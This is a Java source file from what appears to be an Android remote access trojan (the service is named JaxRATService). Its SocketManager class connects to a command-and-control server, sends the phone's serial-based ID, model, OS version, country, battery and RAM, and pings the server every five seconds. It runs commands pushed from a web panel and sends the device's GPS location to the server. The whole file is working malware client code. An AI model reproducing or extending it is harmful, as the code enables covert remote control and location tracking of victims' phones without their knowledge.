package com.ezax.agent;

import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.BatteryManager;
import android.os.Build;
import android.util.Log;
import io.socket.client.IO;
import io.socket.client.Socket;
import io.socket.emitter.Emitter;
import org.json.JSONObject;
import java.net.URISyntaxException;
import java.util.Locale;

public class SocketManager {
    private static Socket mSocket;
    private static final String SERVER_URL = "http://192.168.1.61:5000"; 

    public static void connect(final JaxRATService service) {
        try {
            mSocket = IO.socket(SERVER_URL);
            
            mSocket.on(Socket.EVENT_CONNECT, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    Log.d("JXR_SOCKET", "Terhubung ke Server JXR!");
                    
                    try {
                        JSONObject deviceInfo = new JSONObject();
                        deviceInfo.put("device_id", "HP-" + Build.SERIAL.substring(0, Math.min(Build.SERIAL.length(), 6)));
                        deviceInfo.put("device_name", Build.MANUFACTURER + " " + Build.MODEL);
                        deviceInfo.put("android_version", Build.VERSION.RELEASE);
                        deviceInfo.put("country", new Locale("", Locale.getDefault().getCountry()).getDisplayCountry());
                        
                        IntentFilter ifilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
                        Intent batteryStatus = service.registerReceiver(null, ifilter);
                        int level = batteryStatus != null ? batteryStatus.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) : 0;
                        deviceInfo.put("battery", level);
                        
                        long totalRam = getTotalRAM(service);
                        deviceInfo.put("ram", totalRam + "GB");
                        
                        mSocket.emit("device_connect", deviceInfo);

                        // PING TIAP 5 DETIK
                        new Thread(new Runnable() {
                            public void run() {
                                while (mSocket.connected()) {
                                    try { Thread.sleep(5000); } catch (Exception e) {}
                                    try {
                                        JSONObject pingData = new JSONObject();
                                        pingData.put("device_id", "HP-" + Build.SERIAL.substring(0, Math.min(Build.SERIAL.length(), 6)));
                                        mSocket.emit("device_ping", pingData);
                                    } catch (Exception e) {}
                                }
                            }
                        }).start();

                    } catch (Exception e) {
                        Log.e("JXR_SOCKET", "Gagal ambil info device", e);
                    }
                }
            });

            mSocket.on("kirim_perintah_dari_web", new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    if (args.length > 0 && args[0] != null) {
                        String data = args[0].toString();
                        service.executeCommand(data);
                    }
                }
            });

            mSocket.connect();
        } catch (URISyntaxException e) {
            Log.e("JXR_SOCKET", "URL Error", e);
        }
    }

    private static long getTotalRAM(Context context) {
        android.app.ActivityManager actManager = (android.app.ActivityManager) context.getSystemService(Context.ACTIVITY_SERVICE);
        android.app.ActivityManager.MemoryInfo memInfo = new android.app.ActivityManager.MemoryInfo();
        actManager.getMemoryInfo(memInfo);
        return memInfo.totalMem / (1024 * 1024 * 1024);
    }

    public static void emitGps(JSONObject gpsData) {
        if (mSocket != null) mSocket.emit("kirim_gps_ke_web", gpsData);
    }

    public static void disconnect() {
        if (mSocket != null) { 
            try {
                JSONObject disconnectData = new JSONObject();
                disconnectData.put("device_id", "HP-" + Build.SERIAL.substring(0, Math.min(Build.SERIAL.length(), 6)));
                mSocket.emit("device_disconnect", disconnectData);
            } catch (Exception e) {}
            mSocket.disconnect(); 
            mSocket.off(); 
        }
    }
}
